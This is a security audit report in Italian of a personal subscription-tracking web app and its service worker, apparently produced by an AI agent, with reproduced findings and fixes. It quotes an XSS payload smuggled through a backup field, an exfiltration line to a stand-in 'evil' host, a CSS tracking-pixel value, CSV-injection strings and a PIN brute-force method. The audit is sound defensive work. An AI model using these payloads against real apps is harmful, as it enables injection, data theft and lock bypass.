# Audit di sicurezza e qualità: Quote Abbonamenti (web / PWA / WebView)

Data: 2026-12-13. File analizzati: `index.html` (2142 righe), `sw.js`, `manifest.webmanifest`. Letti anche, solo per contesto, `android/progetto/.../MainActivity.java` e `Bridge.java` (l'audit Android è in `08-audit-android.md`).
Nessun file del sito è stato modificato (`git status` pulito). Script di prova in `/tmp/claude-0/-home-user/3ef34bf5-4897-5f9c-9fa9-ee3ceefda3a4/scratchpad/audit-web/` (`t1_xss.js`, `t2_robust.js`, `t3_proto_csv_url.js`, `t4_dos.js`, `t5_lock.js`, `t6_sw.js`, `t7_csp.js`, `t8_func.js`, `t9.js`). Browser: Chromium (Playwright 1.63), server statico su 127.0.0.1:8837 (SW su localhost:8838, copia con CSP su :8839).

Modello di minaccia usato: app personale, dati solo locali, nessun server. Gli scenari realistici sono tre. (a) Qualcuno ti manda un "backup" JSON e tu lo importi. (b) Qualcuno ha il telefono sbloccato in mano, senza devtools. (c) Il file backup/localStorage viene letto da terzi (backup cloud Android, altri siti sullo stesso origin `patolorini.github.io`).

Legenda: CONFERMATO = riprodotto con test; SOSPETTO = dedotto dal codice o dalla piattaforma ma non riprodotto qui.

---

## Riepilogo (per gravità)

| # | Gravità | Stato | Titolo |
|---|---------|-------|--------|
| 1 | MEDIA | CONFERMATO | XSS da backup malevolo: `settings.accent` finisce in `innerHTML` (Impostazioni) |
| 2 | MEDIA | CONFERMATO | Nessuna CSP: il punto 1 è sfruttabile; una CSP via `<meta>` lo bloccherebbe (provato) |
| 3 | MEDIA/BASSA | CONFERMATO | Il blocco web non scatta al ritorno nell'app se è aperto un foglio (modifica/importa) |
| 4 | MEDIA/BASSA | CONFERMATO | Rinominare una persona perde lo storico pagamenti e genera 5 anni di "arretrati" nei messaggi |
| 5 | BASSA | CONFERMATO | Backup con tipi sbagliati manda in crash l'app (anche in modo permanente) |
| 6 | BASSA | CONFERMATO | `accent` con `url(...)` genera richieste esterne (tracking all'import) |
| 7 | BASSA | CONFERMATO | Numero di telefono: `+41 (0)79...` e numeri senza prefisso vanno al numero sbagliato su WhatsApp/SMS |
| 8 | BASSA | CONFERMATO | Il contatore tentativi PIN si azzera cambiando l'ora di sistema |
| 9 | BASSA | CONFERMATO | Il PIN a 4 cifre con hash non crittografico cade in pochi secondi se l'hash viene letto |
| 10 | BASSA | CONFERMATO | Overlay di blocco non "inert": dati dietro il blocco nell'albero di accessibilità e raggiungibili col Tab |
| 11 | BASSA | CONFERMATO | Service worker: `activate` cancella le cache di tutte le altre app dello stesso origin |
| 12 | BASSA | CONFERMATO | Service worker: salva in cache anche risposte 404/500 e URL con query arbitrarie |
| 13 | BASSA | CONFERMATO | Import grandi: salvataggio che fallisce in silenzio (quota) e lentezza con molti abbonamenti |
| 14 | INFO | CONFERMATO | Prototype pollution: nessun inquinamento globale (verificato), ma `Object.assign` con `__proto__` |
| 15 | INFO | CONFERMATO | CSV injection: già mitigata; ReDoS: assente; link: costruiti solo con cifre |
| 16 | INFO | SOSPETTO | Il blocco web non è una barriera di sicurezza (dati in chiaro in localStorage, origin condiviso) |
| 17 | INFO | CONFERMATO | WebAuthn: nessuna verifica di firma/challenge (accettabile come blocco locale) |
| 18 | INFO | CONFERMATO | Altro: `window.open` senza `noopener`, file interni pubblicati su Pages, manifest senza `id` |

Nessuna vulnerabilità critica o alta: non c'è server, né account, né rete.

---

## Dettaglio

### 1. XSS da backup malevolo via `settings.accent` (MEDIA, CONFERMATO)
- Dove: `THEME_ICON.predefinito = (accent) => \`<svg ...stop-color="${accent}"...fill="${accent}">\`` (riga 589) viene chiamata con `st.accent` in `renderSettings` (riga 1744) e assegnata a `b.innerHTML` (riga 1746). `st.accent` arriva da `load()` (riga 751) e da `openBackup` (riga 1871), e `sanitize()` (righe 725-745) non lo valida. La funzione viene eseguita sempre, a prescindere dal tema scelto.
- Prova (`t1_xss.js`, blocco A, tramite il vero flusso Impostazioni > Importa backup > Sostituisci): backup con `"settings":{"accent":"#f00\"/><img src=x onerror=\"window.__xssA=1\">"}`. Esito: `window.__xssA === 1` appena si apre Impostazioni, e dopo un reload perché l'accent resta salvato. Nessun errore in console.
- Impatto realistico: serve che l'utente importi un file altrui (ingegneria sociale, o backup manomesso su Drive). Poi lo script gira nell'origin dell'app e legge tutti i dati (nomi, numeri, importi, hash PIN) e li esfiltra. Nell'APK non c'è il permesso INTERNET, ma il bridge `Android.openUrl(url)` apre qualunque URI con `ACTION_VIEW` (MainActivity.openExternal), quindi `openUrl("https://evil/?d=...")` esfiltra comunque. Lo script può anche cambiare i dati, programmare notifiche false (`scheduleAll`) e cancellare. Il lock PIN non protegge perché lo script gira dopo lo sblocco. Sul web (GitHub Pages) lo stesso origin è condiviso con gli altri siti `patolorini.github.io`.
- Correzione (due livelli):
  1. Validare tutti i campi di `settings` in `sanitize()`, e usarla anche in `load()`:
     ```js
     const HEX = /^#[0-9a-f]{6}$/i, hasOwn = (o, k) => Object.prototype.hasOwnProperty.call(o, k);
     const st = o.settings;
     if (typeof st.accent !== "string" || !HEX.test(st.accent)) st.accent = "#0F8A7A";
     if (typeof st.theme !== "string" || !hasOwn(THEMES, st.theme)) st.theme = "predefinito";
     if (!hasOwn(BACKS, st.back)) st.back = "tinta";
     if (!["chiaro","scuro","sistema"].includes(st.mode)) st.mode = "sistema";
     if (![0,3,5,7,14].includes(st.fu)) st.fu = 5;
     if (![0,60,300].includes(st.lockDelay)) st.lockDelay = 0;
     ```
  2. Difesa in profondità: `accent` va comunque filtrato dentro `THEME_ICON.predefinito` (`const a = HEX.test(accent) ? accent : "#0F8A7A"`), e va aggiunta la CSP del punto 2.
- Nota: tutti gli altri `innerHTML` sono sicuri (vedi sezione "Pattern verificati sicuri").

### 2. Nessuna CSP (MEDIA come hardening, CONFERMATO l'assenza e l'efficacia del rimedio)
- Dove: `<head>` senza `Content-Security-Policy`. GitHub Pages non permette header personalizzati, quindi serve un `<meta http-equiv>`.
- Prova (`t7_csp.js`): copia di `index.html` con questa CSP (hash calcolato sullo `<script>` inline):
  ```
  default-src 'none'; script-src 'sha256-<hash dello script>'; style-src 'unsafe-inline'; img-src 'self' data:; media-src 'self'; manifest-src 'self'; worker-src 'self'; connect-src 'none'; base-uri 'none'; form-action 'none'; object-src 'none'
  ```
  Esito: uso normale (dati di esempio, 5 schede, 7 temi, fogli di modifica, tutorial): 0 violazioni e 0 errori. L'exploit del punto 1 non si esegue (`window.__xssA` resta undefined, violazione registrata). L'exploit del punto 6 non genera la richiesta esterna (`img-src`).
- Limiti: (a) l'hash va rigenerato a ogni modifica dello script (aggiungere un passo in `build.sh`/workflow, oppure usare `'unsafe-inline'` solo se si rinuncia alla protezione XSS). (b) `frame-ancestors` non funziona nel `<meta>`: il clickjacking/embedding in iframe non è prevenibile su Pages (impatto basso: le azioni sono locali). (c) Sull'APK la pagina gira da `file:///android_asset`: il comportamento di `'self'`/hash con `file:` non è stato provato nella WebView, quindi va verificato su dispositivo prima di includere la CSP nell'APK (SOSPETTO).
- Risorse esterne e privacy: nessun font, CDN, analytics o script di terzi (grep su `http` in `index.html`: solo `https://wa.me/...`, costruito al tocco di "WhatsApp"). I dati lasciano il dispositivo solo per azione dell'utente: WhatsApp/SMS/Copia/Esporta. Nessun problema di privacy passivo.

### 3. Il blocco web non scatta se è aperto un foglio (MEDIA/BASSA, CONFERMATO, solo versione web)
- Dove: `visibilitychange`, righe 2107-2111: `... && $("lock").hidden && $("sheet").hidden) showLock();`.
- Prova (`t5_lock.js`, caso 4): PIN attivo, sbloccato, aperto il foglio "Modifica abbonamento" (mostra nomi e quote), simulati nascondi/mostra: `lock shown again? false`. Senza foglio aperto: `true`. Il tutorial (`#tut`) non è controllato ma `showLock` non lo copre comunque.
- Impatto: chi lascia l'app (PWA su iPhone/Android) con un foglio aperto e riprende la schermata dopo, la ritrova senza blocco, con i dati visibili. Su Android APK `onAppResume` (riga 2118) non ha questa condizione: lì non succede.
- Correzione: rimuovere la condizione `$("sheet").hidden` e nascondere/ricostruire il contenuto sotto il blocco: `if (hiddenAt && lockActive() && Date.now() - hiddenAt >= (S.settings.lockDelay||0)*1000 && $("lock").hidden) showLock();`. Con `showLock` il foglio resta sotto l'overlay (z-index), quindi dopo lo sblocco si riprende da dove si era.

### 4. Rinominare una persona perde lo storico (MEDIA/BASSA, bug funzionale CONFERMATO)
- Dove: i pagamenti sono indicizzati con `${sub.id}|${personKey(nome)}` (righe 448, 869, 881); `editSub` modifica il nome in `members` senza migrare le chiavi.
- Prova (`t8_func.js`, dati di esempio): rinomino "Marco" in "Marco R." in tutti gli abbonamenti. Arretrati prima: 0 voci; dopo: 15 voci (5 mesi per 3 abbonamenti). Il messaggio WhatsApp generato diventa "Mesi passati ancora da pagare ..." con importi già pagati.
- Impatto: l'utente sollecita per errore una persona che ha già pagato (imbarazzo, importi sbagliati). Succede con una semplice correzione di un refuso.
- Correzione: in `editSub` salvataggio, se un membro cambia `personKey` rispetto a `cur.members` allo stesso indice, spostare le chiavi in `S.payments[*]` da `${id}|vecchio` a `${id}|nuovo` (e `S.contacts`). In alternativa dare a ogni membro un `id` stabile e usare quello nelle chiavi.

### 5. Backup con tipi sbagliati: crash, anche permanente (BASSA, CONFERMATO)
`sanitize()` (righe 725-745) sistema solo alcuni campi. Con questi input (`t2_robust.js`, `t9.js`, pagina ricaricata dopo l'import):

| Input nel backup | Effetto osservato |
|---|---|
| `settings.accent` = numero o `true` | `x.slice is not a function` dentro `mix()` (riga 629) chiamata da `applyTheme` in `render()`: la barra delle schede non viene nemmeno creata, **l'app è morta** finché non si cancellano i dati dell'app (persistente, perché salvato) |
| `subs[].cat` = `"constructor"` o `"__proto__"` | il controllo `!CATS[s.cat]` (riga 738) passa; `catSvg` (riga 518) fa `[a,b] = CAT_GRAD[cat]` e lancia: crash di Questo mese, Abbonamenti, Statistiche. Impostazioni resta usabile, quindi "Cancella tutti i dati" salva la situazione |
| `payments[mese][chiave]` senza `on`, con `on` non data, o `true` | `fmtShort(new Date(...))` (riga 1089) fa `MONTHS[NaN].slice`: crash di **Questo mese** (la scheda iniziale) |
| `payments[mese][chiave].amount` stringa | `paymentsCSV` lancia `p.amount.toFixed is not a function` (riga 1859): l'esportazione CSV non fa nulla e non mostra errori |
| `payments[mese]` = `null` | l'anteprima di import (riga 1869) lancia `Object.keys(null)`: il foglio "Importa backup" non si apre e non c'è messaggio |
| `reminders[].rep="una"` con `onceY` non numerico | `whenText` > `fmtShort` lancia: la scheda Promemoria non mostra l'elenco |
| `contacts[...]` numero (non stringa) | il tocco su WhatsApp lancia `phone.replace is not a function` (riga 889) |

Verificati e senza crash: `theme="constructor"/"__proto__"` (per caso: `migrateTheme` alla riga 721 li azzera perché `{...}["constructor"]` è truthy), `twint` oggetto (sanitizzato), nome persona "constructor", `createdAt` a +275760, `history` spazzatura, `total=Infinity`, `trialEnd="abc"`.
- Impatto: nessun problema di sicurezza, ma un backup corrotto o fatto a mano può rendere l'app inutilizzabile. Il caso `accent` è l'unico che richiede la cancellazione dei dati dell'app.
- Correzione: normalizzare in `sanitize()`: `cat` con `Object.prototype.hasOwnProperty.call(CATS, s.cat)`; ogni pagamento a `{ on: validIsoOrNow, amount: +amount || 0 }` oppure scartarlo se non è un oggetto; `contacts` come soli valori stringa; `onceY`/`onceM` con `Number.isInteger`; più i campi di `settings` del punto 1. Avvolgere `render()` in `try/catch` che mostri un messaggio con il pulsante "Reimposta" invece di una pagina vuota.

### 6. `accent` come `url(...)`: richieste esterne (BASSA, CONFERMATO)
- Dove: `themeColors` (righe 637-641) e `applyTheme` (righe 649, 656): in modalità chiara `accent = base` (stringa grezza) va in `--accent` e `--lockbtn`; riga 1764 `lb.style.background = curA`.
- Prova (`t10_cssurl.js`): `settings.accent = "url(http://127.0.0.1:8871/pixel-accent.png)"` > un server di prova riceve 3 richieste (`/pixel-accent.png`, due volte, e la variante maiuscola) all'apertura di Impostazioni.
- Impatto: l'autore del backup vede l'IP e l'orario in cui l'import è stato usato (tracking pixel). Dati non esfiltrati. Con la validazione del punto 1 sparisce.

### 7. Numeri di telefono: destinatario sbagliato (BASSA, CONFERMATO)
- Dove: `intlDigits` (righe 884-890).
- Prova (`t3_proto_csv_url.js`, blocco I): `"+41 (0)79 123 45 67"` > `410791234567` (lo 0 del prefisso locale resta; il corretto è `41791234567`); `"791234567"` > `791234567` (senza prefisso, wa.me lo interpreta come +7...); `"333 1234567"` (numero italiano senza prefisso) > `3331234567`; `"0"` > `41`. I numeri `+41 79...`, `0041...`, `079...` funzionano.
- Impatto: il messaggio con importi e nome può partire verso un numero sconosciuto. Il formato "+41 (0)79" è molto comune in Svizzera.
- Correzione:
  ```js
  function intlDigits(phone) {
    let t = String(phone).trim().replace(/\(0\)/g, "");   // "+41 (0)79" -> "+41 79"
    const d = t.replace(/\D/g, "");
    if (t.startsWith("+")) return d;
    if (d.startsWith("00")) return d.slice(2);
    if (d.startsWith("0")) return "41" + d.slice(1);
    return d.length >= 11 ? d : "";   // senza prefisso e senza 0: non indovinare
  }
  ```
  Più un avviso se il risultato ha meno di 9 cifre.
- Iniezione di URL: **non possibile**. Il numero passa per `replace(/\D/g, "")`, quindi nell'URL entrano solo cifre (prova: `"javascript:alert(1)"` > `"1"`, `"data:text/html,..."` > `"1"`). Il testo passa per `encodeURIComponent` (prova con firma `"><img src=x onerror=alert(1)>&x=1#` e TWINT con newline: tutto codificato nell'URL `https://wa.me/1?text=...`). L'SMS usa `sms:+<cifre>?body=<codificato>`. Non esistono link TWINT: il numero TWINT è solo testo del messaggio.

### 8. Contatore tentativi PIN azzerabile cambiando l'ora (BASSA, CONFERMATO)
- Dove: `showPinOnLock` (righe 2037-2041): il blocco è `Date.now() < pinWaitUntil`, con `pinWaitUntil` calcolato sull'orologio di sistema.
- Prova (`t5_lock.js`, 3a-3d): 5 errori > "Troppi tentativi: aspetta 30 secondi"; il PIN giusto durante l'attesa viene rifiutato (bene); dopo reload l'attesa persiste (`qa.pin.v1 = {"f":5,"w":...}`) (bene). Con `Date.now()` spostato di +1 giorno il PIN giusto viene accettato; con tre spostamenti consecutivi sono stati possibili 15 tentativi senza accumulare attese.
- Impatto: chi ha il telefono sbloccato può cambiare data/ora (Impostazioni) e riprovare a gruppi di 5. Con 10.000 combinazioni è lungo ma fattibile. Rischio basso.
- Correzione: su Android contare l'attesa con `SystemClock.elapsedRealtime()` lato nativo (`Bridge`), oppure memorizzare un `lastSeen` e trattare `Date.now() < lastSeen` come manomissione (non azzerare l'attesa). Sul web non esiste un orologio monotono persistente: accettare il limite e documentarlo.

### 9. PIN a 4 cifre e hash non crittografico (BASSA, CONFERMATO)
- Dove: `hashPin` (righe 1921-1930), `checkPin` (1931). Mix 32 bit (`Math.imul`), 2000 giri, output di 64 bit (16 hex), salt casuale di 12 byte (corretto: `crypto.getRandomValues`).
- Prova: dato `pinSalt`+`pinHash` letti da `S.settings`, la ricerca esaustiva dello spazio 0000-9999 con la funzione dell'app richiede 5,6 s totali in Chromium (PIN 7316 trovato in 4,2 s). In codice nativo/GPU sarebbe millisecondi.
- Impatto: se qualcuno legge `localStorage`/SharedPreferences (backup `adb`/Auto Backup con `allowBackup="true"`, altro sito sullo stesso origin, WebView con root) ottiene il PIN. Con soli 10.000 PIN anche PBKDF2 ad alte iterazioni non cambierebbe molto (minuti), quindi il miglioramento è marginale. L'hash comunque ripetuto in `localStorage` e in SharedPreferences (`save()` righe 757-763) raddoppia i punti di lettura.
- Correzione (a basso costo): usare WebCrypto `PBKDF2` SHA-256 (≥ 200.000 iterazioni) con lo stesso salt; consentire un PIN di 6 cifre o più; su Android tenere il PIN/hash in `EncryptedSharedPreferences`/Keystore e `allowBackup="false"` (o escludere il file dei dati dal backup). Il blocco attuale (4 cifre, contatore) resta adeguato per proteggere da occhi indiscreti, non da attaccanti tecnici.

### 10. Overlay di blocco non "inert" (BASSA, CONFERMATO in Chromium; TalkBack SOSPETTO)
- Dove: `#lock` è solo un `div` sopra `#app`; `#app` non ha `inert` né `aria-hidden` quando il blocco è visibile (righe 2026-2034).
- Prova (`t5_lock.js`, caso 1): con blocco PIN visibile, `ariaSnapshot()` della pagina contiene "SECRET-SUB"/"SECRET-PERSON" (i dati dietro l'overlay), e premendo Tab il focus attraversa i pulsanti di `#app` (`‹`, `›`, WhatsApp, SMS, Copia, schede...) invece di restare nel blocco.
- Impatto: con TalkBack/lettore schermo (navigazione lineare) o tastiera esterna i dati dietro il blocco potrebbero essere letti o attivati senza sbloccare. L'effetto su Android/TalkBack non è stato provato qui; l'albero di accessibilità di Chromium lo espone. Chi ha il telefono sbloccato può attivare TalkBack dal gesto di accessibilità.
- Correzione: in `showLock`/`showIntro` fare `$("app").inert = true; $("sheet").inert = true;` e rimuoverlo in `openLock` (e `aria-hidden` come ripiego). Per i casi già coperti dal `privacy` class, nascondere anche il contenuto (`visibility:hidden` dentro `.privacy #app`).

### 11. Service worker: cancella le cache delle altre app (BASSA, CONFERMATO)
- Dove: `sw.js` riga 9: `keys.filter((k) => k !== VERSION).map((k) => caches.delete(k))`. La Cache Storage è per origin (`patolorini.github.io`), non per percorso, quindi la funzione cancella anche le cache di qualsiasi altra PWA ospitata sotto `patolorini.github.io/...`.
- Prova (`t6_sw.js`): creata la cache `other-app-v1` sullo stesso origin, registrato il SW > dopo l'attivazione `caches.keys()` = `["quote-v32"]`; la cache estranea è stata eliminata. Il contrario vale per ogni altra app con lo stesso schema: cancellerebbe `quote-v32`.
- Correzione: `keys.filter((k) => k.startsWith("quote-") && k !== VERSION)`.

### 12. Service worker: cache di risposte di errore e URL arbitrari (BASSA, CONFERMATO)
- Dove: `sw.js` righe 13-17: `caches.open(VERSION).then((c) => c.put(e.request, copy))` per qualunque GET same-origin, senza controllare `r.ok`; il fallback offline restituisce `index.html` per qualunque richiesta.
- Prove (`t6_sw.js`): (a) il server risponde 500 a `index.html`: la risposta 500 viene messa in cache; poi offline il ricaricamento mostra "Server error" invece dell'app (`S4`): l'app resta inutilizzabile offline fino al prossimo caricamento online riuscito. È un caso realistico durante un deploy o un'interruzione di Pages. (b) 30 richieste `/index.html?x=N` + un 404: 35 voci in cache, 404 incluso; la crescita è illimitata. (c) offline, `fetch('/icons/non-presente.png')` restituisce `200 text/html` (la pagina dell'app).
- Poisoning da terzi: un attaccante MITM non può farlo (HTTPS); un'altra pagina dello stesso origin può scrivere in `quote-v32` (Cache API per origin) e, offline, la copia avvelenata verrebbe servita. Il SW è "network first", quindi l'effetto è solo offline. SOSPETTO (non provato con una seconda app reale).
- Scope: il SW si registra con `sw.js` relativo, quindi scope `/quote-abbonamenti-web/` (verificato `registration.scope`); corretto. Nota di test: la registrazione avviene solo su `https:` o `localhost`, non su `127.0.0.1`.
- Correzione:
  ```js
  .then((r) => { if (r.ok && r.type === "basic") { const copy = r.clone(); caches.open(VERSION).then((c) => c.put(e.request, copy)); } return r; })
  .catch(() => caches.match(e.request, { cacheName: VERSION }).then((r) => r || (e.request.mode === "navigate" ? caches.match("./index.html", { cacheName: VERSION }) : Response.error())))
  ```
  e ignorare la query string per le richieste di navigazione (`ignoreSearch: true` solo in lettura).

### 13. Import grandi e salvataggi che falliscono in silenzio (BASSA, CONFERMATO)
- `save()` (righe 757-763) ignora gli errori di `localStorage.setItem`. Prova (`t4_dos.js`, K): import di un backup valido con un campo extra da 6 MB: toast "Backup importato", ma in `localStorage` restano i vecchi dati (351 byte); dopo il reload si torna ai dati precedenti. Perdita silenziosa di dati sul web (quota circa 5 MB). Con dati reali (pochi KB) non succede.
- Dimensioni: un file da 40 MB viene accettato (apertura del foglio dopo 5,2 s); nessun limite. Con 2000 abbonamenti × 5 persone (700 KB): caricamento 4,9 s e Questo mese 2,4 s (cicli su 60 mesi in `arrearsBefore`). Con 20.000 non si riesce nemmeno a salvare (quota). Rischio solo di blocco temporaneo, sul proprio dispositivo.
- Correzione: in `save()` rilevare l'errore e mostrare un toast "Spazio esaurito: esporta un backup"; in `handle()` rifiutare file > 5 MB o più di ~500 abbonamenti con messaggio.

### 14. Prototype pollution (INFO, CONFERMATO sicuro sul globale)
- Prova (`t3_proto_csv_url.js`, F): backup con `__proto__` e `constructor.prototype` in radice, in `subs[]`, `members[]`, `payments`, `contacts`, `reminders[]`, `settings`. Esito: `Object.prototype` non cambia (nessuna chiave, `({}).polluted_* === undefined`). Le copie con spread (`{...x}`, sanitize) creano proprietà proprie, quindi `__proto__` non agisce come setter. Il blocco non si disattiva (vedi sotto).
- Osservazione: `Object.assign(DEFAULT(), j, ...)` (righe 751 e 1871) invoca il setter di `__proto__` sull'oggetto target: `S` ottiene un prototipo scelto dall'autore del backup (provato: `S.polluted_top === 1`, `S.settings.polluted_set === 1`), e `S` ottiene una chiave propria `constructor`. Oggi nessun codice legge proprietà non definite di `S`/`S.settings`, quindi non è sfruttabile. Non persiste (JSON.stringify ignora il prototipo).
- Scenario simulato con `applyPending` (riga 1030): se `it.m` valesse `"__proto__"`, `S.payments[it.m] = S.payments[it.m] || {}` scriverebbe su `Object.prototype` (provato in isolamento: `polluted = {"on":"x","amount":1}`). `it.m` però è generato dall'app (`mkey`, riga 960), quindi serve una manomissione nativa. Non sfruttabile da un backup.
- Correzione consigliata: in `sanitize()` ricostruire gli oggetti con whitelist (`out = { v:1, subs:[...], payments:{}, ...}`) invece di `Object.assign`, e usare `Object.create(null)` o `Map` per `payments`/`contacts`; scartare le chiavi `__proto__`/`constructor`/`prototype`.
- Blocco: dopo un import ostile con `settings:{lockMode:"nessuno", pinHash:"", ...}` il blocco PIN resta attivo (`lockOnly`/`keep` righe 1850-1852, 1871). Anche "Cancella tutti i dati" lo conserva. Disattivare il PIN da Impostazioni richiede il PIN (`Conferma`). Provato in `t5_lock.js` 5a, 5b, 6.

### 15. CSV, ReDoS, link (INFO, CONFERMATO sicuro)
- CSV (`t3_proto_csv_url.js`, H): nomi con `=HYPERLINK(...)`, `+1+1`, `-2+3`, `@SUM(1)`, tab, CR, `=cmd|' /C calc'!A0`: tutti i valori in tabella (mese, persona, abbonamento) escono preceduti da `'` e racchiusi in `"..."`. L'importo è un numero (`toFixed`). Lacune teoriche non sfruttabili: riga che inizia con spazio o con `\n` non viene prefissata (Excel/LibreOffice non valutano come formula). Effetto collaterale estetico: in Excel l'apostrofo resta visibile.
- ReDoS: le regex (`/[&<>"]/g`, `/\D/g`, `/^[=+\-@\t\r]/`, `/^(\d)\1{3}$/`, `/\.mp4$/`, `/^https?:/`, quelle degli UA) non hanno quantificatori annidati. Misurato con stringhe da 5 milioni di caratteri: `parseAmount` 15-50 ms, `intlDigits` 4 ms, `esc` 5 ms, `guessCat` 89 ms.
- Link: vedi punto 7. Gli unici `href`/URL costruiti sono `https://wa.me/<cifre>?text=<codificato>` e `sms:+<cifre>?body=<codificato>`; il download CSV/JSON usa `URL.createObjectURL` con un nome file generato dall'app (data).

### 16. Il blocco web non è una barriera (INFO, SOSPETTO)
- I dati sono in chiaro in `localStorage` (`qa.data.v1`, compresi hash e salt del PIN) e il contatore in `qa.pin.v1`. Chi ha il browser in mano può leggerli senza devtools nei browser dove la barra degli indirizzi accetta `javascript:` digitato a mano (non provato qui), oppure da una qualunque altra pagina servita da `patolorini.github.io` (stesso origin: `localStorage` e Cache Storage sono condivisi per specifica). Chi ha il telefono in mano può anche azzerare `qa.pin.v1`.
- Va bene per "occhi indiscreti" (come dichiarato), non per un attaccante. Se si vuole di più: dominio dedicato (origin separato), oppure scrivere nel testo "Il blocco impedisce solo di aprire l'app per sbaglio".

### 17. WebAuthn (INFO, CONFERMATO dal codice)
- `webBioRegister`/`webBioCheck` (righe 1935-1945): la challenge è casuale (32 byte) ma non viene verificata; l'app non memorizza la chiave pubblica né controlla la firma o i flag `UV`; `return !!res`. Come gate locale ha senso (l'attaccante deve poter superare il prompt di sistema, e non può falsificare la risposta senza modificare il JS). Non è sicuro contro codice nello stesso origin (vedi punti 1 e 16).
- Buono: `userVerification: "required"`, `residentKey: "discouraged"`, `allowCredentials` con l'id salvato, `authenticatorAttachment: "platform"`; il codice di riserva è obbligatorio prima di attivare Face ID sul web.

### 18. Altri rilievi minori (INFO)
- `openUrl` (riga 934): `window.open(url, "_blank")` senza `"noopener,noreferrer"`: `wa.me` riceve `window.opener` (host fidato, rischio minimo). Correzione: `window.open(url, "_blank", "noopener,noreferrer")`.
- GitHub Pages pubblica tutta la radice del repository: `agenti/` (note interne), `.claude/agents/`, `android/QuoteAbbonamenti.apk`, `video/studio.html`. Quest'ultima incorpora `../index.html` in un iframe: stesso origin, quindi mostra i dati reali di chi la apre. Nessun segreto trovato (keystore non tracciato). Eventualmente servire solo una cartella `docs/` o aggiungere esclusioni.
- `manifest.webmanifest`: valido, `scope` e `start_url` relativi (`./`), icona maskable presente nel manifest e nella cartella `icons/`; manca `"id"` (consigliato per stabilità dell'identità della PWA). Il service worker non mette in cache `icon-maskable-512.png` (non indispensabile).
- Nel WebView (APK) la pagina viene caricata da `file:///android_asset/www/index.html`, quindi il bridge `window.Android` non è esposto a contenuti remoti (`shouldOverrideUrlLoading` apre ogni URL esterno fuori dall'app). `openUrl` accetta qualsiasi URI: oggi la chiamano solo link costruiti dall'app, ma insieme a un'XSS (punto 1) diventa un canale di esfiltrazione. Per il resto vedere `08-audit-android.md`.
- `<meta name="viewport" ... maximum-scale=1>` impedisce lo zoom (accessibilità, WCAG 1.4.4). Non è sicurezza.

---

## Pattern verificati sicuri (nessun falso allarme)
- `el(tag, cls, text)` usa `textContent`: nomi di abbonamenti, persone, note, firma, titoli dei promemoria, toast, TWINT sono sempre testo.
- `esc()` (riga 428) copre `& < > "` ed è usato in tutti i contesti in cui un testo utente finisce in `innerHTML` come nodo di testo: righe 1212 (persone "in pari"), 1523 (nomi in "Più cari"), 1585 (promemoria passati), 1704 (nomi nell'elenco abbonamenti del promemoria), 1713 (anteprima notifica). Il contesto è sempre un nodo di testo, mai un attributo, quindi l'apice non serve.
- `tile()`/`catSvg()` (righe 516-535): `cat` è filtrato da `CATS` (con il crash descritto al punto 5, ma senza iniezione); i colori e le icone sono costanti.
- Tutti gli importi passano da `chf()`/`toFixed()` prima di entrare in `innerHTML` (righe 1138-1142, 1168, 1473, 1481, 1523): input non numerico diventa `NaN`.
- Riga 1640 (`cn.innerHTML = note`): `${s.onceY}` è interpolato senza escape (riga 1635), ma non è raggiungibile: con `onceY` non numerico l'elenco dei promemoria va in errore prima (punto 5), e un valore stringa numerico non può contenere `<`. Resta un pattern fragile: conviene `esc(String(...))` o `Number(...)`.
- `day`, `h`, `m` dei promemoria sono validati con `isFinite` (riga 742); `style=` con valori numerici (`width:${...}%`) o costanti.
- `el("input").value = ...`, `dataset`, `id = "ph-" + p.key`, `htmlFor`: proprietà DOM, non attributi parsati.
- Il blocco PIN: errore su PIN sbagliato incrementa il contatore prima di rispondere, il contatore sopravvive al reload e alla chiusura, il PIN giusto viene rifiutato durante l'attesa, per cambiare/disattivare l'accesso serve sbloccare di nuovo (60 s di finestra `lockVerifiedUntil`), l'import non può disattivare il blocco. `crypto.getRandomValues` per il salt e per le challenge.
- Nessun `eval`, `new Function`, `document.write`, gestore `onclick=` inline, `javascript:` o risorsa di terzi.

## Ordine di intervento suggerito
1. Validazione di `settings` e dei tipi in `sanitize()`/`load()` (punti 1, 5, 6, 14): una sola modifica che chiude XSS, tracking e crash.
2. CSP `<meta>` con hash dello script, rigenerato in `build.sh`/workflow (punto 2), da provare prima sull'APK.
3. Blocco: togliere `$("sheet").hidden` dalla condizione di `visibilitychange`, aggiungere `inert` all'overlay (punti 3, 10).
4. Service worker: prefisso nel `activate`, niente cache di risposte non OK, fallback solo per le navigazioni (punti 11, 12).
5. `intlDigits` e migrazione delle chiavi dei pagamenti quando si rinomina una persona (punti 4, 7).
6. `save()` che segnala il fallimento (punto 13); poi PBKDF2/Keystore e `allowBackup` (punto 9) quando si lavora sul lato Android.
